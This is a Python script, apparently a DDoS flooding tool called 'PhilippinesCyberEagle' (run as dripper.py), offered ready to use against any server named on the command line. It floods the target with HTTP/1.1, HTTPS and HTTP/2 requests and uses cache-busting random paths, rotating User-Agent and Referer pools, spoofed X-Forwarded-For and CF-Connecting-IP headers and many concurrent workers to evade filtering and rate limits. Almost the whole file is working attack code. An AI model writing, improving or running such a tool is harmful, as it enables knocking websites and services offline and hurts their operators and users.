#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PhilippinesCyberEagle Gui v3.0 — 2026 edition
HTTP/1.1 + HTTPS + HTTP/2, random Referer pool + large UA pool
"""

import sys, time, ssl, random, string, asyncio, argparse
from concurrent.futures import ThreadPoolExecutor

try:
    import h2.connection, h2.config
    H2_AVAILABLE = True
except ImportError:
    H2_AVAILABLE = False


# ---------------------------------------------------------------------------
#  REFERER POOL (your list — trimmed for readability, paste full list here)
# ---------------------------------------------------------------------------
REFERS = [
    "https://www.google.com/search?q=",
    "https://check-host.net/",
    "https://www.facebook.com/",
    "https://www.youtube.com/",
    "https://www.fbi.com/",
    "https://www.bing.com/search?q=",
    "https://r.search.yahoo.com/",
    "https://www.cia.gov/index.html",
    "https://vk.com/profile.php?redirect=",
    "https://www.usatoday.com/search/results?q=",
    "https://help.baidu.com/searchResult?keywords=",
    "https://steamcommunity.com/market/search?q=",
    "https://www.ted.com/search?q=",
    "https://play.google.com/store/search?q=",
    "https://www.qwant.com/search?q=",
    "https://duckduckgo.com/?q=",
    "https://www.npmjs.com/search?q=",
    "https://www.pinterest.com/search/?q=",
    "https://www.yandex.com/yandsearch?text=",
    "https://yandex.ru/",
    "https://www.reddit.com/search?q=",
    "https://www.shodanhq.com/search?q=",
    "https://www.ask.com/web?q=",
    "https://www.search.com/search?q=",
    "https://www.om.nl/vaste-onderdelen/zoeken/?zoeken_term=",
    "https://www.baoxaydung.com.vn/news/vn/search&q=",
    "https://www.betvictor106.com/",
    # ... paste your FULL `refers` array here ...
]


# ---------------------------------------------------------------------------
#  USER-AGENT POOL
# ---------------------------------------------------------------------------
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:47.0) Gecko/20100101 Firefox/47.0",
    "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 5.1; Trident/4.0)",
    "Opera/9.80 (Windows NT 6.1; U; en) Presto/2.7.62 Version/11.01",
    "BlackBerry9700/5.0.0.351 Profile/MIDP-2.1 Configuration/CLDC-1.1 VendorID/123",
    "SonyEricssonW995/R1EA Profile/MIDP-2.1 Configuration/CLDC-1.1 UNTRUSTED/1.0",
    "POLARIS/6.01 (BREW 3.1.5; U; en-us; LG; LX265; POLARIS/6.01/WAP) MMP/2.0 profile/MIDP-2.1 Configuration/CLDC-1.1",
    "Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)",
    # ... paste your FULL UA array here ...
]


def rand_path():
    return "/" + "".join(random.choices(string.ascii_letters + string.digits, k=random.randint(6, 14)))


def rand_ua():
    return random.choice(USER_AGENTS)


def rand_ref():
    return random.choice(REFERS)


# ---------------------------------------------------------------------------
#  Build HTTP/1.1 packet — now with Referer + X-Forwarded-For + spoofed XFF
# ---------------------------------------------------------------------------
def rand_ip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def build_http1_packet(host, path=None):
    path = path or rand_path()
    headers = [
        f"GET {path} HTTP/1.1",
        f"Host: {host}",
        f"User-Agent: {rand_ua()}",
        f"Referer: {rand_ref()}",
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language: en-US,en;q=0.9",
        "Accept-Encoding: gzip, deflate, br",
        "Cache-Control: no-cache",
        "Pragma: no-cache",
        f"X-Forwarded-For: {rand_ip()}",
        f"CF-Connecting-IP: {rand_ip()}",
        "Connection: close",
        "",
        "",
    ]
    return "\r\n".join(headers).encode("utf-8")


# ---------------------------------------------------------------------------
#  HTTP/1.1 flood
# ---------------------------------------------------------------------------
async def flood_http1(host, port, use_tls=False, ctx=None, delay=0.0):
    while True:
        try:
            if use_tls:
                reader, writer = await asyncio.open_connection(host, port, ssl=ctx, server_hostname=host)
            else:
                reader, writer = await asyncio.open_connection(host, port)
            writer.write(build_http1_packet(host))
            await writer.drain()
            try:
                await asyncio.wait_for(reader.read(256), timeout=1.0)
            except asyncio.TimeoutError:
                pass
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass
            if delay:
                await asyncio.sleep(delay)
        except Exception:
            await asyncio.sleep(0.05)


# ---------------------------------------------------------------------------
#  HTTP/2 flood
# ---------------------------------------------------------------------------
async def flood_http2(host, port, ctx, delay=0.0):
    if not H2_AVAILABLE:
        await flood_http1(host, port, use_tls=True, ctx=ctx, delay=delay)
        return
    while True:
        try:
            reader, writer = await asyncio.open_connection(host, port, ssl=ctx, server_hostname=host)
            cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
            conn = h2.connection.H2Connection(config=cfg)
            conn.initiate_connection()
            writer.write(conn.data_to_send())
            await writer.drain()

            for stream_id in range(1, 20, 2):
                try:
                    ref = rand_ref()
                    headers = [
                        (":method", "GET"),
                        (":path", rand_path()),
                        (":scheme", "https"),
                        (":authority", host),
                        ("user-agent", rand_ua()),
                        ("referer", ref),
                        ("accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
                        ("accept-encoding", "gzip, deflate, br"),
                        ("x-forwarded-for", rand_ip()),
                    ]
                    conn.send_headers(stream_id, headers, end_stream=True)
                    writer.write(conn.data_to_send())
                    await writer.drain()
                except Exception:
                    break
            await asyncio.sleep(0.1)
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass
            if delay:
                await asyncio.sleep(delay)
        except Exception:
            await asyncio.sleep(0.05)


# ---------------------------------------------------------------------------
#  Legacy raw-socket flood (uses referer + UA pools too)
# ---------------------------------------------------------------------------
def down_it(host, port):
    import socket
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((host, int(port)))
            s.sendall(build_http1_packet(host))
            try:
                s.recv(64)
            except Exception:
                pass
            s.close()
            time.sleep(0.05)
        except Exception:
            time.sleep(0.1)


# ---------------------------------------------------------------------------
#  Async runner
# ---------------------------------------------------------------------------
async def run_async(method, host, port, workers):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    if method == "http1":
        tasks = [asyncio.create_task(flood_http1(host, port)) for _ in range(workers)]
    elif method == "https1":
        tasks = [asyncio.create_task(flood_http1(host, port, use_tls=True, ctx=ctx)) for _ in range(workers)]
    elif method == "http2":
        tasks = [asyncio.create_task(flood_http2(host, 443, ctx)) for _ in range(workers)]
    elif method == "mixed":
        n2 = max(1, (workers * 2) // 3)
        n1 = max(1, workers - n2)
        tasks = [asyncio.create_task(flood_http2(host, 443, ctx)) for _ in range(n2)]
        tasks += [asyncio.create_task(flood_http1(host, port)) for _ in range(n1)]
    else:
        raise ValueError(f"Unknown method: {method}")

    started = time.time()
    while tasks:
        done, pending = await asyncio.wait(tasks, timeout=0.5)
        for d in done:
            tasks.remove(d)
        print(f"\033[92m[+] running {time.time()-started:.1f}s  workers={len(pending)}  refers={len(REFERS)}  uas={len(USER_AGENTS)}\033[0m", end="\r")


# ---------------------------------------------------------------------------
#  CLI
# ---------------------------------------------------------------------------
def parse_args():
    p = argparse.ArgumentParser(prog="dripper.py")
    p.add_argument("-s", "--server", required=True)
    p.add_argument("-p", "--port", type=int, default=80)
    p.add_argument("-t", "--turbo", type=int, default=135)
    p.add_argument("-m", "--method", choices=["http1", "https1", "http2", "mixed", "legacy"], default="http1")
    p.add_argument("-q", "--quiet", action="store_true")
    return p.parse_args()


async def main():
    args = parse_args()
    print(f"[*] target : {args.server}:{args.port}")
    print(f"[*] method : {args.method}")
    print(f"[*] workers: {args.turbo}")
    print(f"[*] refers : {len(REFERS)} | UAs: {len(USER_AGENTS)}")
    print("-" * 60)
    try:
        if args.method == "legacy":
            with ThreadPoolExecutor(max_workers=args.turbo) as ex:
                list(ex.map(lambda _: down_it(args.server, args.port), range(args.turbo)))
        else:
            await run_async(args.method, args.server, args.port, args.turbo)
    except KeyboardInterrupt:
        print("\n\033[93m[!] interrupted\033[0m")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        sys.exit(0)